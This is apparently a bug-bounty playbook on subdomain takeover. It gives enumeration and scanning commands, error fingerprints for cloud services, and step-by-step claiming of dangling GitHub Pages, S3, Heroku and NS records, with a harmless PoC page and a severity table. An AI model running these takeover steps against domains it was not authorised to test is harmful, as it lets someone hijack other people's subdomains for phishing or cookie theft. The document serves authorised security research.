# Hunt: Subdomain Takeover

## What Is It

A subdomain points to an external service (GitHub Pages, Heroku, AWS S3, etc.) that has been deprovisioned. An attacker can claim the resource and serve content from that subdomain.

## Discovery

```bash
# Step 1: Enumerate all subdomains
subfinder -d target.com -o subdomains.txt
amass enum -passive -d target.com >> subdomains.txt
sort -u subdomains.txt -o subdomains.txt

# Step 2: Resolve all subdomains
cat subdomains.txt | httpx -silent -o live.txt
# OR
cat subdomains.txt | dnsx -silent -a -cname -o resolved.txt

# Step 3: Check for CNAMEs pointing to unclaimed services
cat subdomains.txt | dnsx -cname -silent
```

## Automated Detection

```bash
# subjack
subjack -w subdomains.txt -t 100 -timeout 30 -o takeover.txt -ssl

# subzy
subzy run --targets subdomains.txt --concurrency 100

# nuclei with takeover templates
nuclei -l subdomains.txt -t ~/nuclei-templates/takeovers/ -o takeover-nuclei.txt
```

## Service Fingerprints (CNAME + Error Page)

| Service | CNAME Contains | Error Text | Takeover Method |
|---------|----------------|-----------|-----------------|
| GitHub Pages | `github.io` | "There isn't a GitHub Pages site here" | Create repo |
| Heroku | `herokuapp.com` | "No such app" | Heroku CLI |
| AWS S3 | `s3.amazonaws.com` | "NoSuchBucket" | Claim bucket name |
| AWS CloudFront | `cloudfront.net` | "ERROR: The request could not be satisfied" | Create CF distribution |
| Fastly | `fastly.net` | "Fastly error: unknown domain" | Fastly UI |
| Shopify | `myshopify.com` | "Sorry, this shop is currently unavailable" | Shopify CLI |
| Zendesk | `zendesk.com` | "Zendesk: Oops" | Zendesk admin |
| Ghost | `ghost.io` | "Site not found" | Ghost plan |
| Azure | `azurewebsites.net` | "404 Web Site Not Found" | Azure portal |
| Unbounce | `unbouncepages.com` | "The requested URL was not found" | Unbounce |
| Surge.sh | `surge.sh` | "project not found" | `surge` CLI |
| Cargo | `cargocollective.com` | "Oops—there's no site here" | Cargo signup |
| Helpjuice | `helpjuice.com` | "We could not find what you're looking for" | Helpjuice |

## Takeover — GitHub Pages

```bash
# Confirm: subdomain.target.com CNAME → username.github.io
# Error: "There isn't a GitHub Pages site here"

# 1. Create repo: github.com/YOUR_GITHUB_USER/username.github.io
#    OR if sub is blog.target.com → create repo named blog.target.com

# 2. Add CNAME file containing: blog.target.com

# 3. Enable GitHub Pages in repo settings

# 4. Verify: curl https://blog.target.com → your content
```

## Takeover — AWS S3

```bash
# Confirm: subdomain.target.com CNAME → bucket-name.s3.amazonaws.com
# Error: "NoSuchBucket" or "The specified bucket does not exist"

# Extract bucket name from CNAME
BUCKET=$(dig CNAME subdomain.target.com | grep CNAME | awk '{print $NF}' | cut -d. -f1)

# Try to claim (bucket must be in correct region)
aws s3api create-bucket --bucket $BUCKET --region us-east-1

# Upload content
echo "ARGUS Subdomain Takeover PoC" > index.html
aws s3 cp index.html s3://$BUCKET/ --acl public-read

# Enable static website hosting
aws s3 website s3://$BUCKET/ --index-document index.html
```

## Takeover — Heroku

```bash
# Error: "No such app" or "herokucdn.com"
# 1. heroku create app-name (match the CNAME target)
# 2. heroku domains:add subdomain.target.com
```

## DNS Chain Takeover (NXDOMAIN)

```bash
# Subdomain CNAME points to a domain that doesn't exist
# (not just unclaimed service, but totally unregistered domain)

# Check:
dig CNAME sub.target.com
# → sub.target.com CNAME old-vendor.com
dig A old-vendor.com
# → NXDOMAIN (domain not registered!)

# Register old-vendor.com and point it anywhere
# Then claim sub.target.com
```

## Dangling DNS — NS Takeover

```bash
# NS records pointing to expired domains or unclaimed cloud nameservers
dig NS target.com
# → ns1.expired-dns-host.com (which you can register)

# Register the NS domain → control all DNS for target.com
# High impact — this is Critical
```

## PoC Content for Reports

```html
<!-- Use this as your takeover PoC page -->
<!DOCTYPE html>
<html>
<head><title>Subdomain Takeover PoC</title></head>
<body>
<h1>Subdomain Takeover - Security Research</h1>
<p>This page demonstrates that [subdomain.target.com] is vulnerable to subdomain takeover.</p>
<p>This page is served by [your name/handle] as proof of vulnerability.</p>
<p>No malicious content has been served. Please remediate by:</p>
<ol>
  <li>Removing the DNS CNAME record for [subdomain.target.com]</li>
  <li>OR reclaiming the external service</li>
</ol>
</body>
</html>
```

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| Takeover of non-sensitive subdomain | Medium |
| Takeover of subdomain sharing session cookies with main app | High-Critical |
| Takeover enabling CORS bypass on main app | High |
| Takeover enabling cookie theft (same TLD) | Critical |
| NS takeover → full DNS control | Critical |
| Takeover of oauth/sso subdomain | Critical |
